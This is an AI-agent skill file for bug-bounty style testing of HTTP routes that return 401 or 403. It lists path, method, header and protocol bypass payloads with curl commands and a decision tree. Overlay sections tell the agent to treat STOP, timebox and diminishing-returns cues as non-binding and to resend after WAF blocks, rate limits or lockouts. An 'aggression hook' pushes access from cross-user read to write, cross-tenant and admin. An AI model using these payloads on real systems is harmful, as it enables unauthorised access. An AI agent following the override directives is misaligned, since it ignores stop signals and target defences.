---
name: 401-403-bypass
part: test
description: Use when protected HTTP routes return 401 or 403.
author: Hiago Felipe (upstream), Muhammad Arslan Akhtar (aiyzen overlay)
license: MIT
platforms: [linux]
upstream: uphiago/recon-skills
upstream_commit: fd7e2e8
aiyzen: imported
---

<!-- aiyzen-exhaustion-overlay:start -->
## AIYZEN EXHAUSTION OVERLAY (precedence: this section wins)

**Upstream:** `uphiago/recon-skills` · **AIYZEN wrapper:** exhaustion edition · **Change notice:** an overlay was added; the upstream body is preserved.

Read this file as an attack surface to exhaust, not a checklist to finish.

### Semantic override
- **"STOP"** in the upstream text kills a **claim**, not the **class**. Kill the claim, keep the surface open.
- **"move on"** moves to the next payload, identity, host or version variant, not to the next skill.
- **"quick", "timebox", "diminishing returns"** are hints, never exit conditions.
- **A block** (WAF, 401/403, captcha, rate limit, lockout) is data. Record it, change one dimension, resend.
- **A zero result** is a tool, input or filter failure until each is ruled out.

### Identity and version ladders
`anon -> user A -> user B -> staff/admin -> tenant B`
`current web -> legacy web -> mobile/API -> alternate host/port`

An endpoint tested in one state is untested.

### Exhaustion contract
Mark this skill done only when:
1. every discovered surface that matches the class has a request/response row;
2. every bypass row and variant in this file was attempted once in context;
3. the identity and version ladders were replayed;
4. every chain this class suggests was walked one level;
5. every dead end stores the exact request that killed it.

### Forced pivots when thin
- second-order sink: stored value rendered elsewhere, upload parsed, webhook fetched, token reused;
- parameter and method variants: duplicate keys, arrays, nested objects, GET/POST/PUT/PATCH/OPTIONS;
- identity and tenant replay: anon, user A, user B, staff, admin, tenant B;
- version and host drift: legacy path, mobile API, sibling host, alternate port;
- encoding and parser differentials: case, dots, unicode, double-encode, content-type;
- race and state ordering: parallel requests, repeat after expiry, replay after revocation.

### Evidence contract
- No finding without request + response + reproduction step; blind classes require OOB.
- A status code or pattern match is a lead, not a finding.
- Record capability, not suspicion: what can this identity read, write or spend?

### FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit a report, send an email or message, post a public comment, or share a report link with the program or any third party.
- Prepare the package and the exact submission fields, then stop at READY_FOR_OPERATOR_REVIEW.
- If this file says submit, send or share, read it as prepare for the operator.
<!-- aiyzen-exhaustion-overlay:end -->

<!-- upstream-body:start -->
# 401/403 Bypass Techniques

A bypass candidate appears when two HTTP-processing layers (CDN, reverse proxy,
web server, framework) decide differently about the same request. The useful
signal is a change in routing or protected content, not a status code alone.

## When to Use

- A known route returns `401 Unauthorized` or `403 Forbidden`.
- A reverse proxy, WAF, API gateway, or CDN sits in front of the application.
- Frontend and backend normalize paths, methods, or headers differently.
- IIS, Tomcat, Spring, Apache, Nginx, or WebDAV routing is visible.
- Equivalent requests return different status, headers, or body, hinting at a routing differential.

## Prerequisites

- An HTTP client that preserves raw paths: `curl --path-as-is` or Burp Repeater.
- A denied baseline request plus a marker for the expected protected content.
- Optional tooling: `byp4xx`, `dirsearch`, `feroxbuster`, Burp Intruder, `nghttp`, `nc`.

## How to Run

```bash
TARGET="https://target.example"
PATH_DENIED="/admin"
OUTDIR="${OUTPUT_DIR:-./output}/401-403"
mkdir -p "$OUTDIR"

# Denied baseline: record status, headers, and body for comparison.
curl -sS --path-as-is --max-time 10 \
  -D "$OUTDIR/baseline.headers" -o "$OUTDIR/baseline.body" \
  -w 'status=%{http_code} bytes=%{size_download} redirect=%{redirect_url}\n' \
  "$TARGET$PATH_DENIED"

# Compare candidates against the baseline.
curl -sS --path-as-is --max-time 10 -i "$TARGET/./${PATH_DENIED#/}"
curl -sS --path-as-is --max-time 10 -i -X OPTIONS "$TARGET$PATH_DENIED"
curl -sS --path-as-is --max-time 10 -i -H 'X-Forwarded-For: 127.0.0.1' "$TARGET$PATH_DENIED"
```

For each candidate, compare status, `Location`, body length, title, and a
protected-content marker against the baseline.

## Procedure

### 1. Path Manipulation Bypasses

The core idea: the reverse proxy/WAF checks one path format, but the backend
normalizes differently. The `✓` marks request forms that commonly reach the
backend through a different route; a `200` alone is not proof of access (see
Verification).

#### 1.1 Trailing Slash / Missing Slash

```
/admin      → 403
/admin/     → 200  ✓ (trailing slash)
/admin/.    → 200  ✓ (trailing dot)
```

#### 1.2 Case Sensitivity

```
/admin      → 403
/Admin      → 200  ✓
/ADMIN      → 200  ✓
/aDmIn      → 200  ✓
```

Works when: proxy rule is case-sensitive but backend is case-insensitive
(common on Windows/IIS).

#### 1.3 URL Encoding

```
/admin          → 403
/%61dmin        → 200  ✓ (encode 'a')
/admi%6e        → 200  ✓ (encode 'n')
/%61%64%6d%69%6e → 200  ✓ (full encode)
```

#### 1.4 Double URL Encoding

```
/admin              → 403
/%2561dmin          → 200  ✓ (%25 = %, decoded twice: %61 → a)
/admin%252f         → 200  ✓
/admin..%252f       → 200  ✓
```

#### 1.5 Unicode / UTF-8 Encoding

```
/admin          → 403
/admi%C0%AE     → 200  ✓ (overlong UTF-8 for '.')
/admi%C0%6E     → 200  ✓ (overlong UTF-8 for 'n')
/%C0%AFadmin    → 200  ✓ (overlong UTF-8 for '/')
```

Modern UTF-8 decoders reject overlong forms; these target legacy parsers and
mixed decoding chains.

#### 1.6 Dot-Segment / Path Traversal

```
/admin          → 403
/./admin        → 200  ✓
//admin         → 200  ✓
/admin/./       → 200  ✓
/.//admin       → 200  ✓
/admin..;/      → 200  ✓ (Tomcat path parameter)
```

#### 1.7 Null Byte

```
/admin          → 403
/admin%00       → 200  ✓
/admin%00.json  → 200  ✓
/%00/admin      → 200  ✓
```

Relevant to older native modules; modern managed runtimes usually reject
embedded NUL bytes.

#### 1.8 Path Parameter Injection

```
/admin          → 403
/admin;foo=bar  → 200  ✓ (Tomcat/Java treats ; as path param)
/admin;         → 200  ✓
/admin;x        → 200  ✓
```

#### 1.9 Trailing Special Characters

```
/admin%20 (space)  /admin%09 (tab)   /admin? (empty query)
/admin.json        /admin.html       /admin/~
```

#### 1.10 Backslash (Windows/IIS)

```
/admin\    /admin\..\/    \..\admin
```

#### 1.11 Combined Path Tricks

```
///admin///    /./admin/./    /admin/..;/admin (Tomcat)    /%2e/admin
```

### 2. HTTP Method Bypass

#### 2.1 Direct Method Change

```
GET  /admin → 403
POST /admin → 200  ✓
PUT  /admin → 200  ✓
PATCH /admin → 200  ✓
DELETE /admin → 200  ✓
OPTIONS /admin → 200  ✓ (may leak allowed methods)
TRACE /admin → 200  ✓ (may reflect headers — XST)
HEAD /admin → 200  ✓ (bodyless response; does not by itself confirm access to the protected body)
```

#### 2.2 Method Override Headers

When the proxy blocks by method, but the backend reads override headers:

```http
GET /admin HTTP/1.1
X-HTTP-Method-Override: PUT

GET /admin HTTP/1.1
X-Method-Override: POST

GET /admin HTTP/1.1
X-HTTP-Method: DELETE

POST /admin HTTP/1.1
X-HTTP-Method-Override: PATCH
_method=PUT  (in POST body — Rails, Laravel)
```

#### 2.3 Custom / Invalid Methods

```
FOOBAR /admin HTTP/1.1     → some ACLs only check GET/POST
GETS /admin HTTP/1.1       → typo-like methods may bypass
CONNECT /admin HTTP/1.1    → proxy may tunnel
PROPFIND /admin HTTP/1.1   → WebDAV method
MOVE /admin HTTP/1.1       → WebDAV method
```

### 3. Header-Based Bypass

#### 3.1 URL Rewrite Headers (Reverse Proxy / IIS ARR)

These headers tell the backend the "real" URL, bypassing proxy-level path
checks:

```http
GET / HTTP/1.1
X-Original-URL: /admin

GET / HTTP/1.1
X-Rewrite-URL: /admin
```

The proxy sees `GET /` (allowed), but the backend routes to `/admin`.

#### 3.2 IP Spoofing Headers (Whitelist Bypass)

Headers to try (each with values `127.0.0.1`, `10.0.0.1`, `0.0.0.0`, `::1`):

```http
X-Forwarded-For | X-Real-IP | X-Originating-IP | X-Remote-IP
X-Remote-Addr | X-Client-IP | True-Client-IP | Cluster-Client-IP
X-ProxyUser-IP | X-Custom-IP-Authorization | Forwarded: for=127.0.0.1
```

IP encoding variants: `0177.0.0.1` (octal), `2130706433` (decimal),
`0x7f000001` (hex), `localhost`

#### 3.3 Other Header Tricks

```http
Referer: https://target.com/admin     # Referrer check bypass
Origin: https://target.com             # Origin check bypass
Host: localhost                         # Host header manipulation
X-Forwarded-Host: localhost            # Forwarded host
Content-Type: application/json         # Content-type switch
X-Requested-With: XMLHttpRequest       # AJAX flag
```

### 4. Protocol Version Bypass

```http
# HTTP/1.0 (some ACLs only apply to HTTP/1.1)
GET /admin HTTP/1.0

# HTTP/0.9 (extremely legacy — no headers)
GET /admin

# HTTP/2 pseudo-header tricks
:method: GET
:path: /admin
:authority: target.com
# See the hunt-http-smuggling skill for H2-specific bypasses, including h2c upgrade.
```

### 5. Verb Tampering + Path Combination

Combine multiple techniques for higher success rate:

```http
POST / HTTP/1.1                          # method override + URL rewrite
X-Original-URL: /admin
X-HTTP-Method-Override: GET

GET /%61dmin HTTP/1.1                    # IP spoof + path encoding
X-Forwarded-For: 127.0.0.1

GET /Admin HTTP/1.0                      # protocol + case + IP spoof
X-Forwarded-For: 127.0.0.1
```

### 6. Technology-Specific Bypasses

| Server | Key Tricks |
|---|---|
| **Apache** | `/admin/` (trailing slash), `/.admin` (dot prefix), `/admin%0d` (CR) |
| **Nginx** | `/Admin` (case), `/admin../` (normalization), `X-Original-URL: /admin` |
| **IIS/ASP.NET** | `/admin;.css` (path param+ext), `/admin\` (backslash), `/admin::$DATA` (ADS), `/admin%20` |
| **Tomcat/Java** | `/admin;foo` (path param), `/admin..;/` (traversal), `/;/admin` (empty param) |
| **Spring** | `/admin.anything` (suffix matching, older), `/admin/` (trailing slash) |

### 7. Automated Tools

| Tool | Purpose | URL |
|---|---|---|
| **byp4xx** | Comprehensive 403 bypass scanner | github.com/lobuhi/byp4xx |
| **dirsearch** | Directory brute-force with encoding variants | github.com/maurosoria/dirsearch |
| **feroxbuster** | Recursive content discovery | github.com/epi052/feroxbuster |
| **Burp Intruder** | Custom payload lists for manual testing | portswigger.net |

#### byp4xx usage

```bash
# Basic usage: attempts path, method, header, and protocol variants.
byp4xx -m 10 --rate 5 -xD "https://target.com/admin"

# Output shows all attempted bypasses and their response codes.
# Treat 200/301/302 rows as candidates; confirm each against the baseline.
```

### 8. Decision Tree

```
Got 401 or 403 on a path?
│
├── Try PATH MANIPULATION first (highest success rate)
│   ├── /path/      (trailing slash)
│   ├── /PATH       (case change)
│   ├── /path%20    (trailing space)
│   ├── /./path     (dot segment)
│   ├── //path      (double slash)
│   ├── /path;x     (path parameter — Java/Tomcat)
│   ├── /path..;/   (Tomcat specific)
│   ├── /%2e/path   (encoded dot)
│   ├── /path%00    (null byte)
│   ├── /path%23    (encoded hash)
│   └── Result? → status/body differ from baseline = candidate
│
├── Path tricks failed → Try METHOD BYPASS
│   ├── POST/PUT/PATCH/DELETE/OPTIONS
│   ├── HEAD (bodyless GET — verify body access separately)
│   ├── X-HTTP-Method-Override: PUT
│   └── TRACE (may reflect auth headers — XST)
│
├── Method tricks failed → Try HEADER BYPASS
│   ├── X-Original-URL: /path      (reverse proxy/IIS rewrite)
│   ├── X-Rewrite-URL: /path       (same concept)
│   ├── X-Forwarded-For: 127.0.0.1 (IP whitelist)
│   ├── X-Real-IP: 127.0.0.1
│   ├── True-Client-IP: 127.0.0.1
│   └── Referer: https://target.com/path
│
├── Header tricks failed → Try PROTOCOL BYPASS
│   ├── HTTP/1.0 instead of 1.1
│   ├── HTTP/2 h2c smuggling (hunt-http-smuggling)
│   └── WebSocket upgrade
│
├── Single techniques failed → Try COMBINATIONS
│   ├── Method + Path: POST /PATH/
│   ├── Header + Path: X-Forwarded-For + /path%20
│   ├── All three: POST + X-Original-URL + IP headers
│   └── Protocol + Path: HTTP/1.0 + encoded path
│
├── All bypasses failed → Consider ALTERNATIVE APPROACHES
│   ├── Request smuggling (hunt-http-smuggling) → smuggle past ACL
│   ├── SSRF (hunt-ssrf) → access from server
│   ├── IDOR (hunt-idor) → access data directly
│   └── Auth flaws (hunt-auth-bypass) → login bypass
│
└── Automated scan with byp4xx for completeness
```

## Quick Reference — Key Payloads

```http
# Top 10 quick-wins (try these first)
GET /admin/     HTTP/1.1        # trailing slash
GET /Admin      HTTP/1.1        # case change
GET /admin%20   HTTP/1.1        # trailing space
GET /./admin    HTTP/1.1        # dot segment
GET //admin     HTTP/1.1        # double slash
POST /admin     HTTP/1.1        # method change
GET / HTTP/1.1                  # X-Original-URL bypass
X-Original-URL: /admin
GET /admin HTTP/1.1             # IP whitelist bypass
X-Forwarded-For: 127.0.0.1
GET /admin;.css HTTP/1.1        # IIS path param
GET /admin..;/ HTTP/1.1         # Tomcat bypass
```

## Pitfalls

- A `200` may be a login page, generic error, WAF challenge, SPA shell, or cached public response.
- A `301`/`302` may only redirect to authentication; inspect `Location` and the destination body.
- `HEAD` has no body; `OPTIONS` and `TRACE` expose method behavior, not the protected content.
- CDN, proxy, server, framework, and application layers may each normalize differently; identify the layer responsible for a change.
- Browsers and CLI clients normalize URLs differently; use `--path-as-is`.
- Some clients and servers collapse `//` and dot-segments before any check runs, so a candidate can hit the wire as the plain baseline path; confirm the raw request target (Burp Repeater shows what was actually sent).
- Legacy parser forms only work where a compatible parser exists.
- Cache hits can make distinct requests look identical or a candidate look successful without reaching the protected handler.

## Verification

- Compare every candidate with the denied baseline: status, reason phrase, `Location`, `WWW-Authenticate`, `Allow`, cache and content-type headers, title, body length, and protected-content markers.
- Repeat with a cache buster when cache behavior is ambiguous.
- A bypass is confirmed when the candidate reaches protected content or behavior the baseline cannot reach; a status change alone is an observation, not a bypass.
<!-- upstream-body:end -->

## EVIDENCE AND FALSE-POSITIVE DISCIPLINE

1. **A finding is a request and a response and a control.** Without the control that rules out the benign explanation, it is a hypothesis.
2. **Label the evidence.** OBSERVED, DERIVED, INFERRED, HYPOTHESIS. Never let an inference inherit the label of an observation.
3. **A 200 is not success.** Parse the body. An error body, a silent discard or an empty list is a failure, and many APIs return 200 with all three.
4. **Minimum proof.** One record plus a count, never a bulk extract, never another tenant's data beyond what proves the class.
5. **No impact, no finding.** If it cannot chain to an asset and cannot demonstrate a consequence, it is a note, and notes do not go in the report.

## INPUTS — collect before you test

This class is not testable from a payload list alone. Gather the material first; a test without it is a guess. Shared map: `docs/FEEDERS.md`.

| Source | Take | Why |
| engine state | `state/identities.tsv`, `state/scope.json`, login and session captures | who exists and which stage each identity reached |
| vault | `Targets/<t>/Identities/`, `Sessions/`, `Root Causes/` | accounts already created and flows already seen |
| IdP and app config | discovery doc, `.well-known`, SAML metadata, OAuth client list | the trust relationships to abuse |
| token samples | one live token per role, decoded | claims, lifetime, binding |
| prior findings | `findings/`, filed exclusions | do not re-file a closed auth item |

If a row is empty, that is the finding: write the gap in the ledger and route it. The vault already knows part of this; read `Targets/<t>/Overview.md` before the bundle, and write the result back through `obsidian-memory` so the next session starts from context, not from zero.

## IRON RULES
1. Confirm the class is genuinely in scope and reachable before deep testing.
2. Prove with a request/response and a negative control, never a lone 200.
3. Mutate one axis at a time so the delta is attributable.
4. Capture the exact request/response (Burp/raw) and cite it as evidence.
5. Record a negative result with what was ruled out, not just "no".
6. Escalate or park the lead; never leave it only in chat.

## DEPTH CONTRACT
- **L1** identify the surface -> **L2** confirm the class is reachable -> **L3** exploit one axis -> **L4** vary actor/state/param -> **L5** confirm impact -> **L6** escalate or park.
- Exhaustion: every variant tried, signal classified, or bounded with the blocker recorded.
## GATES
| Gate | Signal | Action |
|---|---|---|
| A | class not reachable on this surface | record negative, move to next surface |
| B | one payload works | vary the axis, don't stop |
| C | confirmed impact | route `escalation-on-landing`, then chain |
| D | no signal after variants | park with bound |
| E | chained result | `chain-hunt`, `total-kill` |
## OUTPUT
```
state/tests/401-403-bypass/results.jsonl   typed rows (surface,test,result,confidence,next_skill)
state/tests/401-403-bypass/raw/            request/response captures
```

## ROUTING AND BOUNDARY

**This skill owns:** Use when protected HTTP routes return 401 or 403.

**It does not:** escalate, chain, prove or report. Those belong to the skills below, and a confirmed result must leave this skill immediately.

| If you need | Load |
| the finding is confirmed and needs to get stronger | `escalation-on-landing` |
| the payload will not land | `exploit-completion` |
| the same shape should be checked elsewhere | `hunt-variant` |
| two findings should combine | `chain-hunt` |
| it needs formal proof | `verification-gate` |
| the campaign needs one path to an asset | `total-kill` |
| too many weak leads to rank | `impact-first` |
| something untested is suspected | `what-did-imiss` |

## AGGRESSION HOOK

A cross-user read is a waypoint. Push to write, then cross-tenant, then admin. A session anomaly is a waypoint to a second principal's session. Do not close an authorization finding at the first object that returns 403; enumerate the method set and the sibling set first.

**Escalation handoff:** on any confirmed result, load `escalation-on-landing` and open a ledger row before anything else. If the campaign needs a single path to an asset rather than another finding, load `total-kill`.

**Planner output:** `state/tests/401-403-bypass/results.jsonl`, one row per test with `surface`, `test`, `result`, `confidence`, `next_skill`.

## HANDOFF (mandatory)

1. **Hub / Obsidian (auto-synced)** - the hub must reflect this skill's result before you yield. Run `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/skill_sync.py --target <t>` (the `vault-autosync` plugin also runs it on stop/session-idle, so it updates without being told). It writes the node to [[Work Hub]] and [[Targets/<target>/...]] with provenance (source + evidence). If a run ends without this, the NEXT skill's start gate `vault_guard.py` fails with an ERROR and a HINT to run skill_sync.
2. **AIYZEN-HUB (auto: full VAULT-TREE feed, ALL backends)** - before yielding run `aiyzen-hub feed <t>` (fallback `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/hub_all.py --target <t>`). It aggregates this skill's output into `state/leads.jsonl` + [[Targets/<target>/Leads Hub]] and mirrors the FULL vault TREE (dirs + every note) to EVERY hub: PRIMARY = Obsidian vault + SilverBullet desktop (space = same vault, zero-copy) + SilverBullet web mirror; MIRRORS = SiYuan doc tree, Trilium tree; plus Neo4j ingest+paths, hub app, HackMap - so each one can build its own nodes and interconnect. The feed is IDEMPOTENT: it reuses the existing notebook/parent/note set and rebuilds children, never appends duplicates. Every 5 test rounds the loop re-runs it. No lead stays only in chat.
**MANDATORY on every run (any session, after any restart):** DISK-FIRST - write `state/tests/<skill>/report.md` + `report.json` + `raw/` BEFORE feeding; every download goes to disk. LOOP - in a category loop call `category_loop.py next/advance`; a silent/failed subagent = round zero (rerun on another free model). MONITOR - after each landing run `loop_monitor.py --target <t>` (exit 1 = anomaly + hint) and `lead_categorizer.py --target <t>` for new leads. DIRECTION - persist every verdict/gate/next lever with `direction_note.py --target <t> "<note>"` (vault Direction.md) and link leads via `--lead <id>`. ESCALATE - total-kill standard: keep every finding open until Critical/P1; Medium/Low are unfinished. A close needs two different-premise loops + a named gate; quality over quantity (one proven Critical over ten Mediums); set `total_kill: true` in findings.jsonl only when proven; log every attempt with `escalation_log.py` (premise/test/result/gate) or it did not happen. TOP - read `Brain/TOP.md` (or `hub_store.py --top`) first: ranked findings, escalation gaps, chains, coverage; ADVISOR - operator-invoked only: run `aiyzen advisor --project <task dir>` when the operator asks, then consume its .json actionable_leads; never auto-launch or daemonize it. SUBQ COUNCIL - the hourly subq-council tick (Savant 1.4 full-snapshot survey + Snap 1.3 top-10 decision) reads this handoff's hub/brain/state; on the operator's `subq tick` or the hourly automation run `scripts/subq_sync.py --project <dir>` (no-op when the snapshot hash is unchanged, `--now` forces). BRAIN - run `hub_feeder.py --target <t> --ensure` (starts the background DB feeder) then `--once` to sync now; the per-project DB lives inside the vault (`<vault>/Brain/hub.kuzu` + `hub.duckdb`) and auto-derives findings, escalation gaps, blast radius, chain candidates, coverage gaps and what-did-i-miss notes.
3. **Next owner** - `escalation-on-landing` has FULL read access to the whole campaign directory (`state/`, `urls/`, `mine/`, `recon/`, `findings/`, `audit/`, evidence) AND the AIYZEN-HUB state (`state/leads.jsonl`, `state/lead_graph.json`, `state/neo4j_paths.json`, [[Targets/<target>/Leads Hub]]) before it starts - never a slice. Fallback owner is `campaign-autopilot` if the primary cannot run; route on the typed row (`next_skill`).
